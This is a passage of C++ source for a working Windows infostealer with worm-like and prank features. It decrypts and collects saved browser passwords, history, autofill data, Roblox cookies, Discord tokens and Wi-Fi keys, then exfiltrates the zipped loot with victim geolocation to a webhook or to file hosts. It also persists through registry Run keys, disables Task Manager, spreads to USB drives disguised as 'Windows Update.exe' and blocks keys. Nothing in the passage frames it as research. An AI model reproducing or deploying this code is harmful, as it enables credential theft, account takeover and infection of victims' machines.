                if (e != std::string::npos && e > n && e - n < 80) {
                    std::string nm = p.substr(n, e - n);
                    if (!nm.empty()) return SafeName(nm);
                }
            }
        }
    }
    return SafeName(Narrow(leaf));
}
static void ForEachDir(const std::wstring& root, const std::function<void(const std::wstring&, const std::wstring&)>& cb)
{
    WIN32_FIND_DATAW fd{};
    HANDLE f = FindFirstFileW((root + L"\\*").c_str(), &fd);
    if (f == INVALID_HANDLE_VALUE) return;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (!wcscmp(fd.cFileName, L".") || !wcscmp(fd.cFileName, L"..")) continue;
        cb(root + L"\\" + fd.cFileName, fd.cFileName);
    } while (FindNextFileW(f, &fd));
    FindClose(f);
}
static bool LooksLikeProfile(const std::wstring& dir)
{
    return GetFileAttributesW((dir + L"\\Preferences").c_str()) != INVALID_FILE_ATTRIBUTES
        || GetFileAttributesW((dir + L"\\History").c_str()) != INVALID_FILE_ATTRIBUTES
        || GetFileAttributesW((dir + L"\\Web Data").c_str()) != INVALID_FILE_ATTRIBUTES
        || GetFileAttributesW((dir + L"\\Login Data").c_str()) != INVALID_FILE_ATTRIBUTES;
}
static void ForEachProfile(const std::wstring& root, const std::function<void(const std::wstring&, const std::string&)>& cb)
{
    std::map<std::wstring, std::string> names = LoadProfileNames(root);
    if (LooksLikeProfile(root)) { cb(root, ProfileLabel(root, L"Default", names)); return; }
    ForEachDir(root, [&](const std::wstring& dir, const std::wstring& leaf) {
        if (!LooksLikeProfile(dir)) return;
        cb(dir, ProfileLabel(dir, leaf, names));
    });
}

struct Browser { std::wstring root; const char* tag; const CLSID* clsid; const IID* iid; };

static std::vector<Browser> ChromiumBrowsers()
{
    std::wstring la = LocalAppData(), ad = AppData();
    std::vector<Browser> v;
    v.push_back({ la + L"\\Google\\Chrome\\User Data", "chrome", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Google\\Chrome Beta\\User Data", "chrome_beta", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Google\\Chrome Dev\\User Data", "chrome_dev", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Google\\Chrome SxS\\User Data", "chrome_sxs", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Microsoft\\Edge\\User Data", "edge", &kElevEdgeClsid, &kElevEdgeIid });
    v.push_back({ la + L"\\Microsoft\\Edge Beta\\User Data", "edge_beta", &kElevEdgeClsid, &kElevEdgeIid });
    v.push_back({ la + L"\\Microsoft\\Edge Dev\\User Data", "edge_dev", &kElevEdgeClsid, &kElevEdgeIid });
    v.push_back({ la + L"\\BraveSoftware\\Brave-Browser\\User Data", "brave", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\BraveSoftware\\Brave-Browser-Beta\\User Data", "brave_beta", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Vivaldi\\User Data", "vivaldi", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Yandex\\YandexBrowser\\User Data", "yandex", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Chromium\\User Data", "chromium", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Slimjet\\User Data", "slimjet", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ la + L"\\Epic Privacy Browser\\User Data", "epic", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ ad + L"\\Opera Software\\Opera Stable", "opera", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ ad + L"\\Opera Software\\Opera GX Stable", "opera_gx", &kElevChromeClsid, &kElevChromeIid });
    v.push_back({ ad + L"\\Opera Software\\Opera Crypto Stable", "opera_crypto", &kElevChromeClsid, &kElevChromeIid });
    return v;
}

// ---- history -----------------------------------------------------------
static void GrabHistory(Db& db, const std::wstring& dir, const std::string& name)
{
    std::wstring src = dir + L"\\History";
    if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) return;
    std::wstring tmp = SafeCopy(src, L"h");
    if (tmp.empty()) return;
    std::string out;
    db.Query(tmp, "SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 3000",
             [&](sqlite3_stmt* st) {
                 const unsigned char* u = db.text(st, 0);
                 const unsigned char* ti = db.text(st, 1);
                 long long ts = db.i64 ? db.i64(st, 2) : 0;
                 if (!u) return;
                 out += "[+] site: " + std::string((const char*)u)
                      + (ti ? " | title: " + std::string((const char*)ti) : std::string())
                      + " | date: " + FmtTime(ts / 1000000LL - 11644473600LL) + "\r\n";
             });
    DeleteFileW(tmp.c_str());
    Add(UniqueFile("history", name, ".txt"), out);
}

static void GrabFirefoxHistory(Db& db, const std::wstring& dir, const std::string& name)
{
    std::wstring src = dir + L"\\places.sqlite";
    if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) return;
    std::wstring tmp = SafeCopy(src, L"ff");
    if (tmp.empty()) return;
    std::string out;
    db.Query(tmp, "SELECT url, title, last_visit_date FROM moz_places WHERE last_visit_date IS NOT NULL "
                  "ORDER BY last_visit_date DESC LIMIT 3000",
             [&](sqlite3_stmt* st) {
                 const unsigned char* u = db.text(st, 0);
                 const unsigned char* ti = db.text(st, 1);
                 long long ts = db.i64 ? db.i64(st, 2) : 0;
                 if (!u) return;
                 out += "[+] site: " + std::string((const char*)u)
                      + (ti ? " | title: " + std::string((const char*)ti) : std::string())
                      + " | date: " + FmtTime(ts / 1000000LL) + "\r\n";
             });
    DeleteFileW(tmp.c_str());
    Add(UniqueFile("history", name, ".txt"), out);
}

// ---- autofill ----------------------------------------------------------
static void GrabAutofillWebData(Db& db, const std::wstring& dir, const std::string& name)
{
    std::wstring src = dir + L"\\Web Data";
    if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) return;
    std::wstring tmp = SafeCopy(src, L"af");
    if (tmp.empty()) return;

    std::string out;
    db.Query(tmp, "SELECT name, value, count, date_last_used FROM autofill ORDER BY count DESC LIMIT 3000",
             [&](sqlite3_stmt* st) { DumpRow(db, st, out); });
    if (!out.empty()) out = "--- form fields ---\r\n" + out;

    std::string addr;
    db.Query(tmp, "SELECT * FROM autofill_profiles LIMIT 200",
             [&](sqlite3_stmt* st) { DumpRow(db, st, addr); });
    if (!addr.empty()) out += "\r\n--- addresses ---\r\n" + addr;

    std::string extra;
    db.Query(tmp, "SELECT * FROM autofill_profile_names LIMIT 300",
             [&](sqlite3_stmt* st) { DumpRow(db, st, extra); });
    db.Query(tmp, "SELECT * FROM autofill_profile_emails LIMIT 300",
             [&](sqlite3_stmt* st) { DumpRow(db, st, extra); });
    db.Query(tmp, "SELECT * FROM autofill_profile_phones LIMIT 300",
             [&](sqlite3_stmt* st) { DumpRow(db, st, extra); });
    if (!extra.empty()) out += "\r\n--- profile entries ---\r\n" + extra;

    DeleteFileW(tmp.c_str());
    Add(UniqueFile("autofill", name, ".txt"), out);
}

static void GrabFirefoxAutofill(Db& db, const std::wstring& dir, const std::string& name)
{
    std::wstring src = dir + L"\\formhistory.sqlite";
    if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) return;
    std::wstring tmp = SafeCopy(src, L"fh");
    if (tmp.empty()) return;
    std::string out;
    db.Query(tmp, "SELECT fieldname, value, times_used FROM moz_formhistory ORDER BY times_used DESC LIMIT 3000",
             [&](sqlite3_stmt* st) { DumpRow(db, st, out); });
    DeleteFileW(tmp.c_str());
    Add(UniqueFile("autofill", name, ".txt"), out);
}

// ---- passwords / cookies ----------------------------------------------
static void GrabPasswords(Db& db, const std::wstring& dir, const std::string& name, const std::vector<BYTE>& key)
{
    std::wstring src = dir + L"\\Login Data";
    if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) return;
    std::wstring tmp = SafeCopy(src, L"pw");
    if (tmp.empty()) return;
    std::string out;
    db.Query(tmp, "SELECT origin_url, username_value, password_value FROM logins",
             [&](sqlite3_stmt* st) {
                 const unsigned char* o = db.text(st, 0);
                 const unsigned char* u = db.text(st, 1);
                 if (!o) return;
                 std::string url = (const char*)o;
                 std::string user = u ? (const char*)u : "";
                 std::string pass = ChromiumDecrypt(ColBlob(db, st, 2), key);
                 if (pass.empty() && user.empty()) return;
                 out += "[+] user: " + user + " | password: " + pass + " | website: " + url + "\r\n";
             });
    DeleteFileW(tmp.c_str());
    Add(UniqueFile("passwords", name, ".txt"), out);
}

static void GrabRoblox(Db& db, const std::wstring& dir, const std::string& name, const std::vector<BYTE>& key)
{
    std::string out, token;
    std::set<std::string> seen;

    std::wstring src = dir + L"\\Network\\Cookies";
    if (GetFileAttributesW(src.c_str()) != INVALID_FILE_ATTRIBUTES) {
        std::wstring tmp = SafeCopy(src, L"ck");
        if (!tmp.empty()) {
            db.Query(tmp, "SELECT host_key, name, encrypted_value FROM cookies WHERE host_key LIKE '%roblox%'",
                     [&](sqlite3_stmt* st) {
                         const unsigned char* h = db.text(st, 0);
                         const unsigned char* n = db.text(st, 1);
                         if (!h || !n) return;
                         std::string cname = (const char*)n;
                         std::string val = ChromiumDecrypt(ColBlob(db, st, 2), key);
                         if (cname == ".ROBLOSECURITY" && token.empty()) token = val;
                         out += "[+] cookie: " + std::string((const char*)h) + " | " + cname + " | " + val + "\r\n";
                     });
            DeleteFileW(tmp.c_str());
        }
    }

    std::regex re(R"(_\|WARNING:-DO-NOT-SHARE-THIS\.--Sharing-this-will-allow-someone-to-log-in-as-you-without-your-password\.[A-Za-z0-9+/=_\-|%\.]{50,1500})");
    auto take = [&](const std::string& t) {
        if (!seen.insert(t).second) return;
        if (token.empty()) token = t;
        out += "[+] app cookie: " + t + "\r\n";
    };
    std::wstring ls = dir + L"\\Local Storage";
    ScanDir(ls, re, take);
    ScanDir(ls + L"\\leveldb", re, take);

    if (out.empty()) return;
    if (!token.empty() && !TimeUp()) {
        std::string resp;
        std::wstring hdr = L"Cookie: .ROBLOSECURITY=" + Widen(token) + L"\r\n";
        if (HttpOk(HttpFetch(L"https://users.roblox.com/v1/users/authenticated", L"GET", hdr, {}, resp))) {
            std::string nm = JsonStr(resp, "name"), id = JsonStr(resp, "id");
            if (!nm.empty()) out = "[+] user: " + nm + " | id: " + id + "\r\n" + out;
        }
    }
    Add(UniqueFile("roblox_cookies", name, ".txt"), out);
}

static void GrabDiscord()
{
    std::regex re(R"((?:mfa\.[\w-]{84}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}))");
    std::set<std::string> seen;
    std::string out;

    auto take = [&](const std::string& tok) {
        if (!seen.insert(tok).second || TimeUp()) return;
        std::string resp;
        std::wstring hdr = L"Authorization: " + Widen(tok) + L"\r\n";
        if (!HttpOk(HttpFetch(L"https://discord.com/api/v9/users/@me", L"GET", hdr, {}, resp))) return;
        if (resp.find("\"id\"") == std::string::npos) return;
        std::string disc = JsonStr(resp, "discriminator");
        if (disc == "0") disc = "";
        out += "[+] username: " + JsonStr(resp, "username") + (disc.empty() ? "" : "#" + disc)
             + " | id: " + JsonStr(resp, "id") + " | mail: " + JsonStr(resp, "email")
             + " | phone: " + JsonStr(resp, "phone") + "\r\n[+] token: " + tok + "\r\n\r\n";
    };

    const wchar_t* apps[] = { L"\\discord\\Local Storage\\leveldb", L"\\discordptb\\Local Storage\\leveldb",
                              L"\\discordcanary\\Local Storage\\leveldb", L"\\Lightcord\\Local Storage\\leveldb" };
    for (auto a : apps) ScanDir(AppData() + a, re, take);

    for (auto& b : ChromiumBrowsers()) {
        if (strcmp(b.tag, "chrome") && strcmp(b.tag, "edge") && strcmp(b.tag, "brave")
            && strcmp(b.tag, "chrome_beta") && strcmp(b.tag, "edge_beta")) continue;
        ForEachProfile(b.root, [&](const std::wstring& dir, const std::string&) {
            ScanDir(dir + L"\\Local Storage\\leveldb", re, take);
        });
    }

    std::wstring ff = Env(L"APPDATA") + L"\\Mozilla\\Firefox\\Profiles";
    ForEachDir(ff, [&](const std::wstring& dir, const std::wstring&) {
        std::wstring base = dir + L"\\storage\\default";
        WIN32_FIND_DATAW sd{};
        HANDLE sf = FindFirstFileW((base + L"\\https+++discord.com*").c_str(), &sd);
        if (sf == INVALID_HANDLE_VALUE) return;
        do {
            ScanDir(base + L"\\" + sd.cFileName + L"\\ls", re, take);
        } while (FindNextFileW(sf, &sd));
        FindClose(sf);
    });
    Add("discord_tokens.txt", out);
}

static void GrabWifi()
{
    std::string list = OemToUtf8(RunCmd("netsh wlan show profiles"));
    std::string out;
    size_t p = 0;
    while ((p = list.find(": ", p)) != std::string::npos) {
        size_t e = list.find('\r', p);
        std::string name = list.substr(p + 2, e == std::string::npos ? std::string::npos : e - p - 2);
        p = e == std::string::npos ? list.size() : e;
        while (!name.empty() && name.back() == ' ') name.pop_back();
        if (name.empty()) continue;
        std::string det = OemToUtf8(RunCmd("netsh wlan show profile name=\"" + name + "\" key=clear"));
        size_t k = det.find("Key Content");
        if (k == std::string::npos) continue;
        size_t c = det.find(": ", k);
        if (c == std::string::npos) continue;
        size_t ce = det.find('\r', c);
        std::string key = det.substr(c + 2, ce == std::string::npos ? std::string::npos : ce - c - 2);
        while (!key.empty() && (key.back() == ' ' || key.back() == '\r')) key.pop_back();
        out += "[+] network: " + name + " | password: " + key + "\r\n";
    }
    Add("wifi.txt", out);
}

static std::string BuildVictimBlock()
{
    char name[MAX_COMPUTERNAME_LENGTH + 1]{}; DWORD n = sizeof(name);
    GetComputerNameA(name, &n);
    std::string ip, geo, raw;
    if (HttpOk(HttpFetch(L"https://api.ipify.org", L"GET", {}, {}, ip))) {}
    if (HttpOk(HttpFetch(L"http://ip-api.com/json/?fields=status,country,regionName,city,zip,isp,query", L"GET", {}, {}, raw)))
        geo = JsonStr(raw, "city") + ", " + JsonStr(raw, "regionName") + ", " + JsonStr(raw, "country")
            + " | isp: " + JsonStr(raw, "isp") + " | zip: " + JsonStr(raw, "zip");

    std::string all =
        "name: " + std::string(name) + "\r\n"
        "ip: " + ip + "\r\n"
        "geo: " + geo + "\r\n"
        "user: " + Narrow(Env(L"USERNAME")) + "\r\n"
        "os: " + Narrow(Env(L"OS")) + "\r\n";
    Add("all_info.txt", all);

    return "name: " + std::string(name) + "\n" +
           "ip: " + ip + "\n" +
           "geo: " + geo;
}

static int PostJson(const std::string& json)
{
    URL_COMPONENTS uc{ sizeof(uc) };
    wchar_t host[256]{}, path[2048]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;
    if (!WinHttpCrackUrl(WEBHOOK, 0, 0, &uc)) return 0;

    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, nullptr, nullptr, 0);
    if (!s) return 0;
    SetTimeouts(s);
    HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);
    HINTERNET r = c ? WinHttpOpenRequest(c, L"POST", path, nullptr, nullptr, nullptr, WINHTTP_FLAG_SECURE) : nullptr;
    int code = 0;
    if (r) {
        std::wstring hdr = L"Content-Type: application/json\r\n";
        if (WinHttpSendRequest(r, hdr.c_str(), (DWORD)-1L, (void*)json.data(), (DWORD)json.size(),
                               (DWORD)json.size(), 0) && WinHttpReceiveResponse(r, nullptr)) {
            DWORD sz = sizeof(code);
            WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &code, &sz, WINHTTP_NO_HEADER_INDEX);
        }
        WinHttpCloseHandle(r);
    }
    if (c) WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);
    return code;
}

static int PostZip(const std::string& zip, const std::string& msg)
{
    std::string payload = "{\"content\":\"" + JsonEsc(msg) + "\",\"allowed_mentions\":{\"parse\":[]}}";

    URL_COMPONENTS uc{ sizeof(uc) };
    wchar_t host[256]{}, path[2048]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;
    if (!WinHttpCrackUrl(WEBHOOK, 0, 0, &uc)) return 0;

    std::string B = "----mlb0undary";
    std::string body;
    body += "--" + B + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n"
            "Content-Type: application/json\r\n\r\n" + payload + "\r\n";
    body += "--" + B + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\"info.zip\"\r\n"
            "Content-Type: application/zip\r\n\r\n" + zip + "\r\n";
    body += "--" + B + "--\r\n";

    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, nullptr, nullptr, 0);
    if (!s) return 0;
    SetTimeouts(s);
    HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);
    HINTERNET r = c ? WinHttpOpenRequest(c, L"POST", path, nullptr, nullptr, nullptr, WINHTTP_FLAG_SECURE) : nullptr;
    int code = 0;
    if (r) {
        std::wstring hdr = L"Content-Type: multipart/form-data; boundary=" + Widen(B) + L"\r\n";
        if (WinHttpSendRequest(r, hdr.c_str(), (DWORD)-1L, (void*)body.data(), (DWORD)body.size(),
                               (DWORD)body.size(), 0) && WinHttpReceiveResponse(r, nullptr)) {
            DWORD sz = sizeof(code);
            WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &code, &sz, WINHTTP_NO_HEADER_INDEX);
        }
        WinHttpCloseHandle(r);
    }
    if (c) WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);
    return code;
}

static void GrabAllBrowsers(Db& db)
{
    bool admin = IsAdmin();
    for (auto& b : ChromiumBrowsers()) {
        if (TimeUp()) return;
        if (GetFileAttributesW(b.root.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        std::vector<BYTE> key = ChromiumKey(b.root);
        g_elBroken = false;
        g_elClsid = admin ? b.clsid : nullptr;      // elevator vraagt anders om elevatie
        g_elIid = admin ? b.iid : nullptr;
        ForEachProfile(b.root, [&](const std::wstring& dir, const std::string& label) {
            if (TimeUp()) return;
            Log("profile: " + std::string(b.tag) + " / " + label);
            GrabHistory(db, dir, label);
            GrabAutofillWebData(db, dir, label);
            GrabPasswords(db, dir, label, key);
            GrabRoblox(db, dir, label, key);
        });
    }
    g_elClsid = nullptr;
    g_elIid = nullptr;

    std::wstring ff = Env(L"APPDATA") + L"\\Mozilla\\Firefox\\Profiles";
    ForEachDir(ff, [&](const std::wstring& dir, const std::wstring& folder) {
        if (TimeUp()) return;
        std::string name = SafeName(Narrow(folder));
        Log("profile: firefox / " + name);
        GrabFirefoxHistory(db, dir, name);
        GrabFirefoxAutofill(db, dir, name);
    });
}

static bool RunStealerOnce()
{
    g_zip.clear();
    g_deadline = GetTickCount64() + 45000;
    Log("--- attempt start");

    std::string victim = BuildVictimBlock();

    bool haveDb = false;
    try {
        Db db;
        haveDb = db.Init();
        Log(std::string("sqlite: ") + (haveDb ? "ok" : "FAILED"));

        if (haveDb) {
            GrabAllBrowsers(db);
            GrabDiscord();
        }
        GrabWifi();
    } catch (...) {
        Log("exception during collection");
    }

    // eerst trimmen, dan pas alles.txt bouwen (die is zelf de som van alles)
    size_t total = 0;
    for (auto& e : g_zip) total += e.data.size();
    while (total > 4500000 && g_zip.size() > 1) {
        size_t big = 0;
        for (size_t i = 1; i < g_zip.size(); ++i)
            if (g_zip[i].data.size() > g_zip[big].data.size()) big = i;
        total -= g_zip[big].data.size();
        g_zip.erase(g_zip.begin() + big);
    }

    std::string all;
    for (auto& e : g_zip) all += "===== " + e.name + " =====\r\n" + e.data + "\r\n";
    Add("everything.txt", all);
    Log("files: " + std::to_string(g_zip.size()));

    std::wstring zipPath = TempDir() + L"info.zip";
    if (!BuildZip(g_zip, zipPath)) { Log("zip build failed"); return false; }
    std::string zip;
    if (!ReadAll(zipPath, zip)) { Log("zip read failed"); return false; }
    DeleteFileW(zipPath.c_str());
    Log("zip bytes: " + std::to_string(zip.size()));

    std::string msg = "new victim detected!\n\n" + victim + "\n\ninfo.zip";
    int code = PostZip(zip, msg);
    Log("http zip: " + std::to_string(code));

    if (!HttpOk(code)) {
        // webhook faalt -> uploaden naar file host en de link alsnog sturen
        Log("webhook failed, uploading to host");
        std::string url = UploadCatbox(zip);
        if (url.empty()) { Log("catbox failed"); url = UploadLitterbox(zip); }
        if (url.empty()) { Log("litterbox failed"); return false; }

        Log("uploaded: " + url);
        std::string linkMsg = "new victim detected!\n\n" + victim + "\n\n" + url;
        std::string payload = "{\"content\":\"" + JsonEsc(linkMsg) + "\",\"allowed_mentions\":{\"parse\":[]}}";
        int c2 = PostJson(payload);
        Log("http link post: " + std::to_string(c2));
        return HttpOk(c2);
    }
    return true;
}

static std::atomic<bool> g_stealDone{ false };
static std::atomic<int> g_beat{ 0 };

static void StealLoop()
{
    try {
        CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
        for (int i = 0; i < 4; ++i) {
            if (RunStealerOnce()) break;
            Sleep(6000);
        }
    } catch (...) {
        Log("steal thread exception");
    }
    g_stealDone = true;
}

// =============================== AUDIO ==================================
static IMFPMediaPlayer* g_player = nullptr;

static void SetVolume75()
{
    IMMDeviceEnumerator* en = nullptr;
    if (FAILED(CoCreateInstance(kClsidMMDeviceEnumerator, nullptr, CLSCTX_ALL,
                                kIidIMMDeviceEnumerator, (void**)&en)) || !en) {
        Log("volume: enumerator failed");
        return;
    }
    IMMDevice* dev = nullptr;
    if (SUCCEEDED(en->GetDefaultAudioEndpoint(eRender, eConsole, &dev)) && dev) {
        IAudioEndpointVolume* vol = nullptr;
        if (SUCCEEDED(dev->Activate(kIidIAudioEndpointVolume, CLSCTX_ALL, nullptr, (void**)&vol)) && vol) {
            vol->SetMasterVolumeLevelScalar(0.75f, nullptr);
            Log("volume set to 75");
            vol->Release();
        } else {
            Log("volume: activate failed");
        }
        dev->Release();
    } else {
        Log("volume: no endpoint");
    }
    en->Release();
}

// MFPlay heeft geen SetLooping: zelf terugspoelen en opnieuw starten
static bool RewindAndPlay()
{
    if (!g_player) return false;
    PROPVARIANT pv{};
    pv.vt = VT_I8;
    pv.hVal.QuadPart = 0;
    g_player->SetPosition(MFP_POSITIONTYPE_100NS, &pv);
    return SUCCEEDED(g_player->Play());
}

static void StartWavFallback()
{
    wchar_t win[MAX_PATH]{};
    GetWindowsDirectoryW(win, MAX_PATH);
    std::wstring wav = std::wstring(win) + L"\\Media\\Windows Foreground.wav";
    if (PlaySoundW(wav.c_str(), nullptr, SND_ASYNC | SND_FILENAME | SND_LOOP | SND_NODEFAULT))
        Log("playing fallback wav");
    else
        Log("fallback wav failed");
}

static void AudioThread()
{
    try {
        CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
        SetVolume75();

        std::wstring p = TempDir() + L"ml_sound.mp3";
        bool have = false;
        for (auto u : SOUND_URLS) {
            std::string d;
            int c = HttpFetch(u, L"GET", {}, {}, d);
            Log("sound " + std::to_string(c) + " " + std::to_string(d.size()) + "B " + Narrow(u));
            if (HttpOk(c) && d.size() > 2000) { WriteAll(p, d); have = true; break; }
        }

        if (have) {
            if (SUCCEEDED(MFStartup(MF_VERSION, 0))) {
                if (SUCCEEDED(MFPCreateMediaPlayer(p.c_str(), FALSE, MFP_OPTION_NOSCREENSAVER,
                                                   nullptr, nullptr, &g_player)) && g_player) {
                    g_player->SetVolume(1.0f);
                    if (RewindAndPlay()) Log("playing mp3 (looped)");
                    else Log("first play failed");
                } else {
                    Log("mfplay failed");
                    have = false;
                }
            } else {
                Log("mfstartup failed");
                have = false;
            }
        }

        if (!have) StartWavFallback();

        MSG m{};
        int deadBeats = 0;
        for (int i = 0; i < 14400; ++i) {          // ~1 uur
            while (PeekMessageW(&m, nullptr, 0, 0, PM_REMOVE)) { TranslateMessage(&m); DispatchMessageW(&m); }

            if (g_player) {
                MFP_MEDIAPLAYER_STATE st = MFP_MEDIAPLAYER_STATE_EMPTY;
                if (SUCCEEDED(g_player->GetState(&st))) {
                    if (st == MFP_MEDIAPLAYER_STATE_STOPPED) {
                        if (RewindAndPlay()) deadBeats = 0; else ++deadBeats;
                    } else if (st == MFP_MEDIAPLAYER_STATE_PAUSED || st == MFP_MEDIAPLAYER_STATE_EMPTY) {
                        if (FAILED(g_player->Play())) ++deadBeats; else deadBeats = 0;
                    } else {
                        deadBeats = 0;
                    }
                    if (deadBeats > 8) { Log("player dead, wav fallback"); StartWavFallback(); deadBeats = 0; }
                }
            }
            Sleep(250);
        }
    } catch (...) {
        Log("audio thread exception");
    }
}

// =============================== VISUAL =================================
constexpr int MELT_W = 150;
constexpr DWORD MARKER_LIFE = 5000;
constexpr size_t MARKER_MAX = 70;
static int MX, MY, MW, MH;
static int g_tick = 0;
static bool g_inverted = false;
static HICON g_err = nullptr, g_warn = nullptr;
static POINT g_lastMark{ -999, -999 };
static DWORD g_lastMarkMs = 0;
static HHOOK g_hook = nullptr;

struct Marker { int x, y, s; HDC mem; HBITMAP bmp, old; DWORD born; bool inv; };
static std::vector<Marker> g_markers;

static LRESULT CALLBACK KbHook(int code, WPARAM w, LPARAM l)
{
    if (code < 0) return CallNextHookEx(g_hook, code, w, l);
    switch (w) {
    case WM_KEYDOWN:
    case WM_KEYUP:
    case WM_SYSKEYDOWN:
    case WM_SYSKEYUP:
        {
            KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)l;
            if (k->vkCode == VK_ESCAPE || k->vkCode == VK_TAB ||
                k->vkCode == VK_LWIN || k->vkCode == VK_RWIN)
                return 1;
        }
        break;
    }
    return CallNextHookEx(g_hook, code, w, l);
}

static bool MarkerNear(int x, int y)
{
    for (auto& m : g_markers) {
        int cx = m.x + m.s / 2, cy = m.y + m.s / 2;
        int dx = cx - x, dy = cy - y;
        if (dx * dx + dy * dy < 26 * 26) return true;
    }
    return false;
}

static void ExpireMarkers(HDC dc, bool all)
{
    DWORD now = GetTickCount();
    for (size_t i = 0; i < g_markers.size();) {
        Marker& m = g_markers[i];
        if (all || now - m.born >= MARKER_LIFE) {
            BitBlt(dc, m.x, m.y, m.s, m.s, m.mem, 0, 0, SRCCOPY);
            if (m.inv != g_inverted) BitBlt(dc, m.x, m.y, m.s, m.s, nullptr, 0, 0, DSTINVERT);
            SelectObject(m.mem, m.old);
            DeleteObject(m.bmp);
            DeleteDC(m.mem);
            g_markers.erase(g_markers.begin() + i);
        } else {
            ++i;
        }
    }
}

static void DrawMarker(HDC dc, int x, int y)
{
    HICON ic = (rand() % 3) ? g_err : g_warn;
    if (!ic) return;

    Marker m{};
    m.s = 18 + rand() % 24;
    if (m.s > MW || m.s > MH) return;
    m.x = x + rand() % 29 - 14 - m.s / 2;
    m.y = y + rand() % 29 - 14 - m.s / 2;
    if (m.x < MX) m.x = MX;
    if (m.y < MY) m.y = MY;
    if (m.x + m.s > MX + MW) m.x = MX + MW - m.s;
    if (m.y + m.s > MY + MH) m.y = MY + MH - m.s;

    m.mem = CreateCompatibleDC(dc);
    m.bmp = CreateCompatibleBitmap(dc, m.s, m.s);
    if (!m.mem || !m.bmp) {
        if (m.mem) DeleteDC(m.mem);
        if (m.bmp) DeleteObject(m.bmp);
        return;
    }
    m.old = (HBITMAP)SelectObject(m.mem, m.bmp);
    BitBlt(m.mem, 0, 0, m.s, m.s, dc, m.x, m.y, SRCCOPY);
    m.born = GetTickCount();
    m.inv = g_inverted;
    DrawIconEx(dc, m.x, m.y, ic, m.s, m.s, 0, nullptr, DI_NORMAL);
    g_markers.push_back(m);
}

// =============================== PAYLOAD ================================
static void InstallSelf()
{
    std::wstring primary = InstallPrimary();
    std::wstring self = SelfPath();

    if (_wcsicmp(self.c_str(), primary.c_str())) {
        if (CopyFileW(self.c_str(), primary.c_str(), FALSE)) {
            SetFileAttributesW(primary.c_str(), FILE_ATTRIBUTE_HIDDEN);
            return;
        }
        // bestaat al en draait al -> primaire pad aanhouden, niet nog een kopie maken
        if (GetFileAttributesW(primary.c_str()) != INVALID_FILE_ATTRIBUTES) return;
        Log("install to windir failed, fallback");
    } else {
        return;
    }

    std::wstring fb = InstallFallback();
    if (!_wcsicmp(self.c_str(), fb.c_str())) return;
    SHCreateDirectoryExW(nullptr, (AppData() + L"\\Microsoft\\Windows\\Lite").c_str(), nullptr);
    if (CopyFileW(self.c_str(), fb.c_str(), FALSE))
        SetFileAttributesW(fb.c_str(), FILE_ATTRIBUTE_HIDDEN);
}
static void Persist()
{
    std::wstring exe = InstallExe();
    RegSetStr(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite", exe.c_str());
    if (IsAdmin()) RegSetStr(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite", exe.c_str());
    RegSetStr(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", L"load", exe.c_str());
    RegSetDword(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", 1);
}
static void Spread()
{
    for (wchar_t d = L'D'; d <= L'Z'; ++d) {
        std::wstring root = std::wstring(1, d) + L":\\";
        if (GetDriveTypeW(root.c_str()) != DRIVE_REMOVABLE) continue;
        std::wstring dst = root + L"Windows Update.exe";
        if (!CopyFileW(SelfPath().c_str(), dst.c_str(), FALSE)) continue;
        SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN);
    }
}
static void Uninstall()
{
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite");
